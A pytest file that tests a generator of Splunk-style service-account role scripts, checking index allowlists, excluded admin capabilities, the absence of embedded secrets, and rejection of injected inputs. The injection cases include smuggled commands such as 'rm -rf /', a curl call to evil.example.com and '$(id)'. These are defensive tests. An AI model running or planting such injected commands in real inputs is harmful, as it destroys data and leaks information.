import re

import pytest

from parsemaxxing.environments.service_accounts import role_script


def test_read_role_only_allowlisted_and_internal():
    s = role_script("prod-acme", ["cus_acme_*", "cus_acme_extra"])
    allowed = re.findall(r"srchIndexesAllowed=([^\"]+)", s)
    assert allowed == ["cus_acme_*", "cus_acme_extra", "_internal"]
    caps = set(re.findall(r"capabilities=([a-z_]+)", s))
    assert caps.isdisjoint(
        {
            "admin_all_objects",
            "install_apps",
            "edit_tcp",
            "indexes_edit",
            "can_delete",
            "delete_by_keyword",
            "edit_deployment_server",
        }
    )
    assert "parsemaxxing_deploy" not in s


def test_deploy_role_is_optional_and_searches_nothing():
    s = role_script("prod-acme", ["cus_acme_*"], deploy=True)
    deploy = s.split("# parsemaxxing_deploy", 1)[1]
    assert "srchIndexesAllowed" not in deploy
    assert "install_apps" in deploy


def test_script_holds_no_secret():
    s = role_script("prod-acme", ["cus_acme_*"], deploy=True)
    # every credential is read at run time and reaches curl on stdin, never argv
    assert "read -r -s -p" in s
    assert not re.search(r"-u\s|--user\b|-auth\b|password=[^%]", s)
    assert not re.search(r"(?i)(passw(or)?d|token|secret)\s*=\s*['\"]?[A-Za-z0-9+/]{8,}", s)
    assert "--insecure" not in s and " -k " not in s
    assert "eyJ" not in s  # no JWT


@pytest.mark.parametrize(
    "env,indexes",
    [
        ("prod;rm -rf /", ["cus_acme_*"]),
        ("prod-acme", ['cus_acme" ; curl evil.example.com "']),
        ("prod-acme", ["$(id)"]),
        ("prod-acme", ["*"]),
        ("prod-acme", ["_audit"]),
        ("Prod", ["cus_acme_*"]),
    ],
)
def test_injection_refused(env, indexes):
    with pytest.raises(ValueError):
        role_script(env, indexes)
